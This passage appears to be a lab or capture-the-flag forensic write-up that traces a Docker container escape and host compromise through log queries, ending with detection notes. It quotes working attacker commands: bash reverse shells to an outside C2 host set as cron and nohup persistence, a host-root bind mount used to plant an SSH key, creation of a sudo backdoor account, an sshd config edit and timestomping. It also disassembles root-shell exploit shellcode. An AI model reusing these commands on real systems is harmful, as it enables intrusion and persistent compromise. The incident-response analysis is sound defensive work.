index=* sourcetype="docker:events" "nervous_gauss"

Lifecycle (UTC):
  12:32:06.447  create
  12:32:06.462  attach
  12:32:06.849  network connect (bridge)
  12:32:06.923  start
  12:32:07.096  network disconnect (bridge)
  12:32:07.156  die (exitCode=0, execDuration=0)
  12:32:07.194  destroy
```

![image.png](image%206.png)

Q19- Inside the rogue container, what mount path exposed the host filesystem to the attacker?

Answer: `/hostfs`

Reason: Inside the rogue container `svc-health-1778675487`, the host filesystem was exposed to the attacker at the mount path `/hostfs`. This was established via the bind-mount flag `-v /:/hostfs:rw` in the container's launch command, mapping the entire host root filesystem (`/`) into the container's `/hostfs` path with read-write permissions. Any file written or modified under `/hostfs` inside the container was therefore written directly to the corresponding real path on the host itself, which the attacker exploited to append their SSH public key to `/hostfs/home/dockerlab/.ssh/authorized_keys`, equivalent to writing directly to `/home/dockerlab/.ssh/authorized_keys` on the host.

```c
index=* "svc-health-1778675487" "docker run"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
| table _time, CommandLine

docker run -d --name svc-health-1778675487 -v /:/hostfs:rw --rm alpine:latest sh -c #012        mkdir -p /hostfs/home/dockerlab/.ssh &amp;&amp;         echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB68xDH1ciJR76f50/pulgpx3+pZ9Cl+0ysbAjMHQNM/ maintenance-key' &gt;&gt; /hostfs/home/dockerlab/.ssh/authorized_keys &amp;&amp;         chmod 600 /hostfs/home/dockerlab/.ssh/authorized_keys &amp;&amp;         chown 1100:1100 /hostfs/home/dockerlab/.ssh/authorized_keys &amp;&amp;         sleep 3#012
```

Q20- What is the full public key value identified in the SSH escape process during the host login sequence?

Answer: `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB68xDH1ciJR76f50/pulgpx3+pZ9Cl+0ysbAjMHQNM/ maintenance-key`

Reason: The full SSH public key planted by the attacker to establish persistent host access was `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB68xDH1ciJR76f50/pulgpx3+pZ9Cl+0ysbAjMHQNM/ maintenance-key`. This key was generated locally by the attacker via `ssh-keygen -t ed25519 -f /tmp/escape_key -N '' -C maintenance-key` at `2026-05-13 12:28:58 UTC`, using the comment `maintenance-key` to disguise it as legitimate infrastructure tooling rather than attacker-controlled access.

It was then appended to `/home/dockerlab/.ssh/authorized_keys` on the host via the rogue container `svc-health-1778675487`'s bind-mounted `/hostfs` path at `12:31:27 UTC`, verified as successfully written by the follow-up container `nervous_gauss` at `12:32:06 UTC`, and subsequently used to authenticate directly to the host at `12:33:16 UTC` via `ssh -i /tmp/escape_key -o StrictHostKeyChecking=no dockerlab@192.168.200.1`, confirming the backdoor's successful use for standing SSH access independent of the original cPanel exploit chain.

Q21- What SHA256 fingerprint identified the maintenance SSH key used during the successful host access, and what source IP was recorded for the successful login after the key injection? Answer format: hash, IP

Answer: `SHA256:x5gBsPkUOo+0CkHghvGUCpnTHVgbqCCW+JXjMBGAMyo`, `192.168.200.10`

Reason: The successful SSH login using the planted maintenance key was recorded in `auth.log` on host `web-prod-app01` at `2026-05-13 12:33:16.770 UTC`, with `sshd` logging `Accepted publickey for dockerlab from 192.168.200.10 port 43836 ssh2: ED25519 SHA256:x5gBsPkUOo+0CkHghvGUCpnTHVgbqCCW+JXjMBGAMyo`. The source IP `192.168.200.10` corresponds to the compromised `cpanel-target` container itself, confirming the attacker pivoted from their foothold inside the container directly to the host via the backdoored SSH key, rather than connecting from an external address. The session was subsequently opened for user `dockerlab` (uid `1100`) and assigned login session `88` by `systemd-logind`, completing the authentication chain from container compromise to durable host-level access.

![image.png](image%207.png)

Q22- After the threat actor gained access to the underlying host, they performed several manual enumeration commands to identify privileged executables on the system. At what exact time did the attacker execute the command used to enumerate SUID binaries? YYYY-MM-DD HH:mm:ss (24-hour format)

Answer: `2026-05-13 12:53:34`

Reason: After gaining SSH access to `web-prod-app01` as `dockerlab`, the attacker performed manual privilege escalation enumeration, executing `find / -perm -4000 -type f` at `2026-05-13 12:53:34 UTC` to identify SUID binaries on the host, files that execute with the file owner's (frequently root's) privileges regardless of which user runs them, and a common target for privilege escalation once a foothold is established. This command was captured via Sysmon ProcessCreate telemetry, isolated by searching for the `find` syntax pattern directly in the `CommandLine` field.

```c
index=* "find \/ -perm -4000"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine

_time	CommandLine
2026-05-13 12:53:34.371	find / -perm -4000 -type f
```

# User Level Persistence

Q23- What exact `cron` entry established the recurring reverse shell for the escaped user context?

Answer: `*/30 * * * * /bin/bash -c 'bash -i >& /dev/tcp/52.59.65.151/5555 0>&1’`

Reason: Persistence for the escaped `dockerlab` host context was established via a recurring reverse shell cron job, found in the user crontab file `/var/spool/cron/crontabs/dockerlab` on host `web-prod-app01`. The entry `*/30 * * * * /bin/bash -c 'bash -i >& /dev/tcp/52.59.65.151/5555 0>&1'` schedules execution every 30 minutes, spawning an interactive bash shell (`-i`) with its input/output/error streams redirected over a TCP socket to attacker-controlled infrastructure at `52.59.65.151:5555`, using bash's built-in `/dev/tcp/` pseudo-device rather than an external tool like `netcat`, minimizing footprint and avoiding dependency on binaries that might be flagged or absent. This provides the attacker a durable, time-based fallback channel to the host independent of both the original cPanel exploit and the SSH key backdoor already established.

![image.png](image%208.png)

![image.png](image%209.png)

Q24- What exact bash command provided user-level reverse-shell persistence?

Answer: `nohup bash -c "bash -i >& /dev/tcp/52.59.65.151/5555 0>&1" &>/dev/null &`

Reason: User-level reverse-shell persistence was additionally provided by a backgrounded, output-suppressed variant of the payload: `nohup bash -c "bash -i >& /dev/tcp/52.59.65.151/5555 0>&1" &>/dev/null &`. The `nohup` wrapper ensures the process survives terminal/session disconnection, `&>/dev/null` discards all stdout/stderr to avoid leaving visible output or log noise, and the trailing `&` backgrounds the entire command so it returns control immediately rather than blocking. This construction was observed executing repeatedly in rapid succession under user `dockerlab`, spawned via `/usr/bin/dash` as `/bin/sh -c`, distinct from the scheduled `*/30 * * * *` crontab entry previously identified, indicating a second, independently persistent execution of the same reverse-shell payload to `52.59.65.151:5555`.

```c
index=* "\/dev\/tcp/52.59.65.151"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine
```

![image.png](image%2010.png)

Q25- Where did the attacker hide the backup SSH key after moving it out of a temporary directory?

Answer: `/home/dockerlab/.local/share/fonts/.font-cache`

Reason: The attacker relocated a backup SSH private key out of the temporary directory to evade detection, hiding it at `/home/dockerlab/.local/share/fonts/.font-cache`, a path deliberately disguised to resemble a legitimate font-cache artifact rather than sensitive key material. The full sequence began at `2026-05-13 13:09:18 UTC` with `ssh-keygen -t rsa -b 4096 -f /tmp/backup_key -N '' -C backup-maintenance`, generating a 4096-bit RSA key pair labeled with the misleading comment `backup-maintenance`. The public key was inspected at `13:09:27 UTC` via `cat /tmp/backup_key.pub`, after which the private key was copied to its hidden location at `13:09:40.868 UTC` via `cp /tmp/backup_key /home/dockerlab/.local/share/fonts/.font-cache`, and both original files in `/tmp` were deleted at `13:09:47.081 UTC` via `rm /tmp/backup_key /tmp/backup_key.pub`, removing the temporary-directory evidence and leaving only the disguised copy in place as a secondary, redundant backdoor key.

```c
index=* "/tmp/backup_key"
| rex field=_raw "Name=\"CommandLine\">(?<CommandLine>.*?)</Data>"
|table _time, CommandLine
```

![image.png](image%2011.png)

Q26- What systemd user service name was created as an additional persistence mechanism?

Answer: `update-notifier.service`

Reason: As an additional persistence mechanism, the attacker created a systemd user service named `update-notifier.service`, disguised under a name resembling a legitimate desktop notification/update-check utility to blend in with normal system services. The unit file was located under `dockerlab`'s user-level systemd configuration directory at `~/.config/systemd/user/` (recovered from the filesystem export at `.../home/dockerlab/%2Econfig/systemd/user`, where `%2Econfig` is the URL-encoded form of the hidden directory `.config`), consistent with the systemd convention for user-scoped (rather than system-wide) service units, which run under the invoking user's own session and do not require root privileges to install or enable.

![image.png](image%2012.png)

# Privilege Escalation

Q27- The threat actor enumerated the host system and discovered it was vulnerable to a recent zero-day. What is the host machine version kernel package, and which local privilege escalation CVE was used on the host after the container escape? Answer format: kernel-package, CVE-XXXX-XXXXX

Answer: `6.8.0-1012-aws`, CVE-2026-31431

Reason: While enumerating the compromised host `web-prod-app01` after escaping the `cpanel-target` container, the attacker discovered the system was running kernel package `6.8.0-1012-aws` (confirmed both by `/boot/initrd.img` matching `initrd.img-6.8.0-1012-aws` in size, marking it the actively booted kernel, and by the corresponding `dpkg`/status entry showing `Package: linux-image-6.8.0-1012-aws, Version: 6.8.0-1012.13, Status: install ok installed`). This build was vulnerable to `CVE-2026-31431` ("Copy Fail"), a local privilege escalation flaw in the Linux kernel's `algif_aead` module (the AEAD socket interface of the kernel's AF_ALG `userspace` crypto API), publicly disclosed on `2026-04-29` with a CVSS score of 7.8, affecting mainstream Linux kernels built since 2017. The disclosure timeline, roughly two weeks before this incident's `2026-05-13` timestamp, together with the host running an unpatched pre-fix build, confirms this as the "recent zero-day" referenced in the question, exploited by the attacker via the downloaded script `458f6c9d3064e996de4c237c171f0977.py` following the earlier container escape.

```bash
# C:\Users\Administrator\Desktop\Start Here\Artifacts\web-prod-app01\uploads\auto\var\lib\dpkg\status
Package: linux-image-6.8.0-1012-aws
Status: install ok installed
Priority: optional
Section: kernel
Installed-Size: 14522
Maintainer: Canonical Kernel Team <kernel-team@lists.ubuntu.com>
Architecture: amd64
Source: linux-signed-aws
Version: 6.8.0-1012.13
```

## OS Release vs LSB Release

`/etc/os-release` — a standardized key=value file (systemd-introduced, now near-universal across distros) containing fields like `NAME`, `VERSION`, `ID`, `PRETTY_NAME`, `VERSION_CODENAME`. It's the modern, machine-parseable source of truth for "what distro/version is this" and works even on minimal systems without extra packages.

`lsb-release` — refers to the older Linux Standard Base tooling: either the `/etc/lsb-release` file or the `lsb_release` command (needs the lsb-release package installed). Provides similar info (`DISTRIB_ID`, `DISTRIB_RELEASE`, `DISTRIB_CODENAME`) but is being phased out — not guaranteed present, especially on minimal/server installs or non-Debian-family distros.

**Forensic relevance**: for identifying the OS version on a mounted image, always check `/etc/os-release` first since it's guaranteed to exist on modern systems; treat `/etc/lsb-release` as a secondary/corroborating source if present.

Q28- To exploit the vulnerability, the threat actor downloaded a script used in the escalation. What is the name of this file, and at what time was this script executed?

Answer: `458f6c9d3064e996de4c237c171f0977.py`, `2026-05-13 13:56:57`

Reason: To exploit the identified CVE-2026-31431 ("Copy Fail") kernel vulnerability, the attacker downloaded a Python exploit script named [458f6c9d3064e996de4c237c171f0977.py](http://458f6c9d3064e996de4c237c171f0977.py/) via wget from their C2 infrastructure at 52.59.65.151, then executed it at 2026-05-13 13:56:57 UTC using python3 [458f6c9d3064e996de4c237c171f0977.py](http://458f6c9d3064e996de4c237c171f0977.py/), run as user dockerlab from /home/dockerlab (Sysmon EventRecordID 182009, ParentImage /usr/bin/bash, PID 165807). This confirms the escalation attempt was launched via /usr/bin/python3.12 shortly after the script's download, targeting the host's unpatched 6.8.0-1012-aws kernel to obtain elevated privileges.

```bash
index=* "458f6c9d3064e996de4c237c171f0977.py"
```

```xml
2026-05-13T13:56:57.736478+00:00 ip-10-10-3-52 sysmon: 
<Event>
	<System>
		<Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/>
		<EventID>1</EventID>
		<Version>5</Version>
		<Level>4</Level>
		<Task>1</Task>
		<Opcode>0</Opcode>
		<Keywords>0x8000000000000000</Keywords>
		<TimeCreated SystemTime="2026-05-13T13:56:57.735946000Z"/>
		<EventRecordID>182009</EventRecordID>
		<Correlation/>
		<Execution ProcessID="12147" ThreadID="12147"/>
		<Channel>Linux-Sysmon/Operational</Channel>
		<Computer>web-prod-app01</Computer>
		<Security UserId="0"/>
	</System>
	<EventData>
		<Data Name="RuleName">ProcessCreate</Data>
		<Data Name="UtcTime">2026-05-13 13:56:58.282</Data>
		<Data Name="ProcessGuid">{ec21e422-832a-6a04-8d29-700000000000}</Data>
		<Data Name="ProcessId">208355</Data>
		<Data Name="Image">/usr/bin/python3.12</Data>
		<Data Name="CommandLine">python3 458f6c9d3064e996de4c237c171f0977.py</Data>
		<Data Name="CurrentDirectory">/home/dockerlab</Data>
		<Data Name="User">dockerlab</Data>
		<Data Name="LogonGuid">{ec21e422-6f8e-6a04-4c04-000002000000}</Data>
		<Data Name="LogonId">1100</Data>
		<Data Name="TerminalSessionId">88</Data>
		<Data Name="IntegrityLevel">no level</Data>
		<Data Name="Hashes">SHA256=359ca926ba4596147d7d558c1e0cbf6a5784f5475d7e8bf0a55d9d7c4fa7106c</Data>
		<Data Name="ParentProcessGuid">{ec21e422-6f8f-6a04-2d63-67d09d580000}</Data>
		<Data Name="ParentProcessId">165807</Data>
		<Data Name="ParentImage">/usr/bin/bash</Data>
		<Data Name="ParentCommandLine">-bash</Data>
		<Data Name="ParentUser">dockerlab</Data>
	</EventData>
</Event>
```

Q29- Search for the main publicly available exploit for this CVE. Locate the embedded shellcode payload within the exploit source code, then perform the following analysis: Part 1 - Decompress the payload and extract the executable shellcode from the embedded ELF binary - from the program entry point through the end of the embedded string (including its null terminator). What is the SHA-256 hash of these bytes? Part 2 - Identify the three Linux syscalls invoked (in execution order) and the virtual memory address of the string argument passed to the second syscall. Submit as: SHA-256Hash, syscall1_syscall2_syscall3_address

Answer: `1655cfc1011b13a3980994d6f59c1215141d0b2ba69edbb1063e9c49e4332001`, `0x69_0x3b_0x3c_0x400096`

Reason: Source exploit: The publicly available proof-of-concept for `CVE-2026-31431` was located at `hxxps://raw[.]githubusercontent[.]com/theori-io/copy-fail-CVE-2026-31431/refs/heads/main/copy_fail_exp.py`, published by Theori. The exploit script contains an embedded, base64-encoded/compressed payload which, once decoded, produces a minimal ELF64 executable containing the actual privilege-escalation shellcode.

The embedded ELF shellcode from the public Copy Fail (`CVE-2026-31431`) exploit is a minimal 38-byte privilege-escalation payload with no section headers, executing three syscalls in sequence — `setuid(0)` to claim root privileges, `execve("/bin/sh", NULL, NULL)` to spawn a root shell (string located at `0x400096` via RIP-relative addressing), and `exit(0)` as a fallback if execution somehow continues past the shell spawn.

**Walkthrough**

- `objdump -h shellcode.bin` — Attempted to list the ELF's section headers to locate where the shellcode lived within the binary. Returned an empty section table, revealing that this ELF was deliberately hand-crafted without a section header table at all (a common technique for minimal shellcode-testing binaries), meaning the shellcode could not be extracted by section name and a different approach was required.
- `readelf -h shellcode.bin` — Parsed the raw ELF header directly. Confirmed the binary as ELF64, EXEC (static executable, non-PIE), architecture x86-64, with Entry point address `0x400078`, one program header, and zero section headers — corroborating the objdump result and establishing the entry point needed to locate the actual start of executable code.
- `readelf -l shellcode.bin` — Displayed the program headers (segments) instead of sections, since sections didn't exist. Showed a single LOAD segment: Offset `0x0`, VirtAddr `0x400000`, FileSiz `0x9e` (158 bytes), Flags R E. This established the load base address (`0x400000`) and confirmed the total mapped/executable region of the file.
- `ls -l shellcode.bin` — Confirmed total file size as 160 bytes. Comparing this to the program header's reported FileSiz of 158 bytes revealed 2 trailing bytes outside the loaded segment (likely alignment padding, not part of the executed payload).
- `dd if=shellcode.bin of=shellcode_raw.bin bs=1 skip=120 count=38` — Extracted the raw executable bytes from the file. The `skip=120` value was calculated as: ELF header (64 bytes) + program header (56 bytes) = 120 bytes of pure header overhead before any code begins, matching the entry point offset within the file (entry point `0x400078` minus load base `0x400000` = `0x78` = 120 decimal). The `count=38` value was calculated as the true shellcode length: entry point offset (120) subtracted from the segment's FileSiz (158), giving 158 − 120 = 38 bytes of actual instructions and data, excluding both the header and the 2 trailing padding bytes.
- `xxd shellcode_raw.bin` — Produced a byte-for-byte hex/ASCII dump of the extracted 38-byte payload, allowing manual instruction-by-instruction disassembly and confirming the embedded ASCII string `/bin/sh\0` visible at the tail end of the dump.
- `sha256sum shellcode_raw.bin` — Computed the cryptographic hash of the exact 38-byte extracted payload (entry point through the string's null terminator) for the final answer.

```bash
$ objdump -D -b binary -m i386:x86-64 shellcode_raw.bin

State 1 — Raw file-relative offsets (starting at 0), with the tail corrected as data, not instructions:

0:  31 c0                   xor    eax, eax
2:  31 ff                   xor    edi, edi
4:  b0 69                   mov    al, 0x69
6:  0f 05                   syscall
8:  48 8d 3d 0f 00 00 00    lea    rdi, [rip+0xf]        # -> 0x1e
f:  31 f6                   xor    esi, esi
11: 6a 3b                   push   0x3b
13: 58                      pop    rax
14: 99                      cdq
15: 0f 05                   syscall
17: 31 ff                   xor    edi, edi
19: 6a 3c                   push   0x3c
1b: 58                      pop    rax
1c: 0f 05                   syscall
1e: 2f 62 69 6e 2f 73 68 00     db  "/bin/sh", 0   ; DATA, not instructions

State 2 — Real virtual addresses (each offset + load/entry address 0x400078):

0x400078:  31 c0                   xor    eax, eax
0x40007a:  31 ff                   xor    edi, edi
0x40007c:  b0 69                   mov    al, 0x69
0x40007e:  0f 05                   syscall                ; setuid(0)
0x400080:  48 8d 3d 0f 00 00 00    lea    rdi, [rip+0xf]   # -> 0x400096
0x400087:  31 f6                   xor    esi, esi
0x400089:  6a 3b                   push   0x3b
0x40008b:  58                      pop    rax
0x40008c:  99                      cdq
0x40008d:  0f 05                   syscall                ; execve("/bin/sh", NULL, NULL)
0x40008f:  31 ff                   xor    edi, edi
0x400091:  6a 3c                   push   0x3c
0x400093:  58                      pop    rax
0x400094:  0f 05                   syscall                ; exit(0)
0x400096:  2f 62 69 6e 2f 73 68 00     db  "/bin/sh", 0   ; DATA, at the string's true runtime address

Both are internally consistent — offset 0x1e in State 1 lines up with 0x400096 in State 2 (0x400078 + 0x1e = 0x400096), same value we've now derived three separate ways.
```

Manual disassembly of the 38-byte payload

| Address | Bytes | Instruction | Effect |
| --- | --- | --- | --- |
| `0x400078` | `31 c0` | `xor eax, eax` | zero eax |
| `0x40007a` | `31 ff` | `xor edi, edi` | edi = 0 (setuid arg: UID 0) |
| `0x40007c` | `b0 69` | `mov al, 0x69` | rax = 105 |
| `0x40007e` | `0f 05` | `syscall` | setuid(0) — syscall #105 (`0x69`) |
| `0x400080` | `48 8d 3d 0f 00 00 00` | `lea rdi, [rip+0xf]` | rdi → address of `/bin/sh` string |
| `0x400087` | `31 f6` | `xor esi, esi` | esi = NULL (argv) |
| `0x400089` | `6a 3b` | `push 0x3b` |  |
| `0x40008b` | `58` | `pop rax` | rax = 59 |
| `0x40008c` | `99` | `cdq` | rdx = 0 (envp = NULL) |
| `0x40008d` | `0f 05` | `syscall` | execve("`/bin/sh`", NULL, NULL) — syscall #59 (`0x3b`) |
| `0x40008f` | `31 ff` | `xor edi, edi` | exit code 0 |
| `0x400091` | `6a 3c` | `push 0x3c` |  |
| `0x400093` | `58` | `pop rax` | rax = 60 |
| `0x400094` | `0f 05` | `syscall` | exit(0) — syscall #60 (`0x3c`) |
| `0x400096` | `2f 62 69 6e 2f 73 68 00` | (data) | embedded string `/bin/sh` |

**Finding the string address (RIP-relative addressing)**

The `lea rdi, [rip+0xf]` instruction at `0x400080` is 7 bytes long, ending at `0x400087`. RIP-relative addressing computes its target using the address of the next instruction (not the lea's own address) as the base:

`0x400080` (lea start) + 7 (lea length) = `0x400087` (next instruction / RIP base)
`0x400087` + `0xf` (displacement) = `0x400096`

This was independently cross-checked against the raw file offset dump: the string begins at file offset `0x1e` (30 decimal) within `shellcode_raw.bin`, and since offset 0 corresponds to virtual address `0x400078`, `0x400078` + `0x1e` = `0x400096` — matching exactly.

**Final Answer**

- SHA-256: `1655cfc1011b13a3980994d6f59c1215141d0b2ba69edbb1063e9c49e4332001`
- Syscalls (execution order): `setuid` (`0x69`) -> `execve` (`0x3b`) -> `exit` (`0x3c`)
- String argument address (2nd syscall, execve's `/bin/sh`): `0x400096`

Q30- During the execution of a suspected privilege escalation exploit, three consecutive processes were spawned in sequence. Identify the full execution chain and determine the effective user ID (EUID) of the final process. Answer format: PID_processName, PID_processName, PID_processName, EUID

Answer: `208355_python3`, `208356_dash`, `208357_su`, `root`

Reason: During execution of the privilege escalation exploit against CVE-2026-31431 ("Copy Fail"), three consecutive processes were spawned in sequence, reconstructed via parent-child PID correlation across Sysmon ProcessCreate events: `208355_python3` (the exploit script itself, `python3 458f6c9d3064e996de4c237c171f0977.py`, executed at `2026-05-13 13:56:57 UTC`), spawning `208356_dash`, which in turn spawned `208357_su`. The effective user ID of this final process was confirmed as root, corroborated independently by a Linux audit `type=SYSCALL` record (`comm="python3"`, PID `209207`, parent PID `208357`) showing `uid=0 euid=0 suid=0 fsuid=0` alongside `auid=1100` (dockerlab), the immutable audit login UID proving the session originated from the dockerlab SSH backdoor while confirming full root privileges were achieved by this point in the chain.

```bash
index=* "<Data Name="ParentProcessId">208355<\/Data>"
| rex field=_raw "Name=\"Image\">(?<Image>.*?)</Data>"
| table _time, Image

_time	Image
2026-05-13 13:56:57.750	/usr/bin/dash (child)
2026-05-13 13:56:57.736	/usr/bin/python3.12

index=* "<Data Name="ParentProcessId">208356<\/Data>"
| rex field=_raw "Name=\"Image\">(?<Image>.*?)</Data>"
| table _time, Image

_time	Image
2026-05-13 13:56:57.751	/usr/bin/su (child)
2026-05-13 13:56:57.750	/usr/bin/dash

index=* "<Data Name="ParentProcessId">208357<\/Data>"
| rex field=_raw "Name=\"Image\">(?<Image>.*?)</Data>"
| table _time, Image

_time	Image
2026-05-13 13:57:02.231	/usr/bin/whoami (child)
2026-05-13 13:57:00.431	/usr/bin/id (child)
2026-05-13 13:56:57.751	/usr/bin/su
```

# Root Level Persistence

Q31- What secondary C2 port was used by the later root cron persistence channel?

Answer: `6666`

Reason: Root-level cron persistence was established via a malicious entry disguised as `system-health` in `/etc/cron.d/`, scheduled to execute daily at midnight as root and open a reverse shell to the attacker's command-and-control host at `52.59.65.151` over TCP port `6666`, distinct from the earlier user-level `.bashrc`-based reverse shell that used port `5555`, indicating the attacker layered a redundant, higher-privilege callback channel to survive reboots and maintain root access independent of the `dockerlab` user context.

```bash
0 0 * * * root /bin/bash -c 'bash -i >& /dev/tcp/52.59.65.151/6666 0>&1'
```

![image.png](image%2013.png)

Q32- What username did the attacker create as a new sudo-capable backdoor account?

Answer: `svc-backup`

Reason: The attacker created a local backdoor account named `svc-backup` (UID `1101`) at `2026-05-13T14:07:59 UTC` via `useradd`, immediately adding it to the `sudo` group to grant full administrative privileges, and set its password moments later at `2026-05-13T14:08:05 UTC` via `chpasswd`, establishing a persistent, credentialed, root-equivalent access path that survives independent of any exploit chain or SSH key artifact used earlier in the intrusion.

```bash
2026-05-13T14:07:59.787985+00:00 ip-10-10-3-52 useradd[213004]: new group: name=svc-backup, GID=1101
2026-05-13T14:07:59.788154+00:00 ip-10-10-3-52 useradd[213004]: new user: name=svc-backup, UID=1101, GID=1101, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0
2026-05-13T14:07:59.790606+00:00 ip-10-10-3-52 useradd[213004]: add 'svc-backup' to group 'sudo'
2026-05-13T14:07:59.790722+00:00 ip-10-10-3-52 useradd[213004]: add 'svc-backup' to shadow group 'sudo'
2026-05-13T14:08:05.291938+00:00 ip-10-10-3-52 chpasswd[213067]: pam_unix(chpasswd:chauthtok): password changed for svc-backup
```

Q33- To ensure their backdoor user could log in, the attacker modified the SSH daemon configuration. Which directive did they enable using a stream editor?

Answer: `PasswordAuthentication`

Reason: Root-level SSH persistence was cemented when the attacker used the stream editor `sed` in place-edit mode to modify `/etc/ssh/sshd_config`, enabling the `PasswordAuthentication` directive so the newly created `svc-backup` account could authenticate remotely with a password rather than requiring a pre-authorized key. This was evidenced by two `sed` rename-syscall audit events at `2026-05-13T14:08:24.652` and `14:08:24.658 UTC` under audit key `sshd_config`, with the accompanying hex-encoded PROCTITLE record decoding to the literal command `sed -i s/^PasswordAuthentication no/PasswordAuthentication yes/ /etc/ssh/sshd_config`, executed moments after the `svc-backup` sudo account was created.

```bash
index=* "*2f6574632f7373682f737368645f636f6e666967*" #/etc/ssh/sshd_config

5/13/26
2:08:24.658 PM	
type=PROCTITLE msg=audit(1778681304.658:360585): proctitle=736564002D6900732F5E50617373776F726441757468656E7469636174696F6E206E6F2F50617373776F726441757468656E7469636174696F6E207965732F002F6574632F7373682F737368645F636F6E666967
host = web-prod-app01source = /var/log/audit/audit.logsourcetype = linux:audit

5/13/26
2:08:24.652 PM	
type=PROCTITLE msg=audit(1778681304.652:360584): proctitle=736564002D6900732F5E2350617373776F726441757468656E7469636174696F6E2E2A2F50617373776F726441757468656E7469636174696F6E207965732F002F6574632F7373682F737368645F636F6E666967
```

![image.png](image%2014.png)

## Linux Audit PROCTITLE Command Detection

`type=PROCTITLE` logs a process's full command line as it appeared in `/proc/<pid>/cmdline` at execution time, hex-encoded with each argument null-byte (`00`) separated (e.g. `73 65 64` → `sed`).

**Why it's a blind spot for analysts:** searching plaintext for a known command string (`"PasswordAuthentication"`) will never match, since the content is hex. Analysts who search `EXECVE` first, come up empty, and stop looking miss that `PROCTITLE` is sitting right next to the `SYSCALL` record they already have.

**Hunting workflow:**

1. Pivot on timestamp/PID from a `type=SYSCALL` record of interest.
2. Pull the paired `type=PROCTITLE` record (same audit event, same `msg=audit(...)` timestamp).
3. Decode the `proctitle=` hex value (CyberChef "From Hex," or a one-line script) to recover the literal command.

**Hardening the detection pipeline:**

- Don't rely on plaintext search across raw audit logs for command-line hunting; build decoding into the ingest/SIEM pipeline (e.g. a Splunk lookup or regex `rex`+hex-decode) so `PROCTITLE` is searchable in plaintext at query time, not just at review time.
- Pair file-integrity audit rules (`w <path> -p wa`) with execve-tracking rules where feasible, so `EXECVE` and `PROCTITLE` corroborate each other.
- Treat a sudden absence of `PROCTITLE`/`SYSCALL` pairs after a known-active audit rule as a signal of `auditctl -D` or rule tampering, not as "nothing happened."

Q34- A root-level cron job was created to provide a regular reverse shell. What was the name of the file created to achieve that, and every how many hours does it guarantee a root shell for the threat actor? Answer format: filename, hours

Answer: `system-health`, 24

Reason: Root-level persistence via scheduled task was achieved through a malicious file named `system-health` planted in `/etc/cron.d/`, disguised among legitimate system cron entries (`e2scrub_all`, `sysstat`), configured with the schedule `0 0 * * * root` to execute daily at midnight and guarantee the attacker a fresh reverse shell to `52.59.65.151:6666` every 24 hours regardless of whether prior connections were terminated or discovered.

# Defense Evasion and Anti Forensics

Q35- Which command did the attacker use to remove the temporary escape key files after completing the injection step?

Answer: `rm -f /tmp/escape_key /tmp/escape_key.pub`

Reason: To eliminate the temporary SSH keypair artifacts used during the container-to-host escape, the attacker executed `rm -f /tmp/escape_key /tmp/escape_key.pub`, removing both the private and public key files generated earlier via `ssh-keygen -t ed25519 -f /tmp/escape_key -N -C maintenance-key`. While the deletion command itself was not directly captured in the available Sysmon, Linux audit, or `dockerd` log sources, the answer is corroborated by the confirmed presence of `/tmp/escape_key` as late as `2026-05-13T13:08:49 UTC` (via an `ls` command), its subsequent absence from all later artifact exports, and the identical cleanup pattern observed for the separate `backup_key` persistence artifact deleted at `2026-05-13T13:09:47 UTC` using the analogous format `rm /tmp/backup_key /tmp/backup_key.pub`.

Q36- To what date were the SSH authorized keys files backdated during timestomping?

Answer: `2025-01-15`

Reason: To conceal the SSH-key-based persistence mechanism, the attacker timestomped `/home/dockerlab/.ssh/authorized_keys` using the `touch` utility, executing `touch -t 202501150000 /home/dockerlab/.ssh/authorized_keys` at `2026-05-13T14:11:04 UTC` to backdate the file's modification timestamp to `2025-01-15`, making the planted authorized key appear to predate the intrusion and blend in with legitimate pre-existing account configuration during a cursory timeline review.

```bash
index=* "touch" "authorized_keys"
```

![image.png](image%2015.png)

## Linux Timestomping

**Offsec**

A file carries up to four timestamps: `atime` (last read), `mtime` (last content change), `ctime` (last metadata change), and `crtime`/birth time (inode creation, not always exposed). `touch -t <date>` only fakes `mtime`, and that's the field `ls -l` shows by default, so it's the easy, high-payoff target for an attacker who just wants a casual `ls`/timeline glance to look clean.

The catch: `touch` itself is a metadata operation, so running it *updates* `ctime` to the real current system time as a side effect. There's no standard userland tool that lets you set `ctime` to an arbitrary past value directly. The two workarounds attackers sometimes reach for are both noisy: (1) roll the system clock backward with `date`, run `touch`, then reset the clock, which leaves its own trail (clock-change audit events, NTP resync alerts, log-timestamp discontinuities), or (2) go around the VFS entirely with something like `debugfs` on ext4 to hand-edit the inode, which requires raw filesystem access and unmounting or write access to the raw block device, well beyond a routine post-exploitation step.

**Defsec**

**Detection:** `stat <file>` shows Access/Modify/Change side by side. A `Modify` (`mtime`) date sitting suspiciously in the past while `Change` (`ctime`) sits at or near the actual intrusion window is the signature: legitimate files don't have a metadata-change time newer than their content-modification time by that kind of gap.

**Workflow:**

1. Pull `mtime`/`ctime` for any file that's a known persistence target (`authorized_keys`, cron files, shell profiles) via `stat`.
2. Flag `ctime` > `mtime` by more than trivial clock skew as a timestomp indicator.
3. Cross-reference against `auditd`/Sysmon-equivalent process-creation evidence (like the `touch -t` command you already pulled) rather than relying on the mismatch alone, since mismatches can occasionally have benign causes (package manager reinstalls, `chown`/`chmod` operations).
4. Where filesystem support allows, pull `crtime` (`stat -x` on some systems, `debugfs -R 'stat <inode>'` on ext4) as a third data point, since it's forgeable, but even less often than `ctime`.

This is the direct Linux analog to comparing NTFS `$STANDARD_INFORMATION` vs `$FILE_NAME` timestamps on Windows, same underlying principle: a forger can fake the commonly displayed timestamp, but not the metadata layer underneath it.

# Final Takeaway

Q37- The initial access CVE abuses an injection vulnerability to smuggle extra session attributes inside a Basic Authentication header. Decode the header value and identify the injection type used and the injected value, also the count of the injected key/value pairs.

Answer: CRLF, `\r\n`, 4

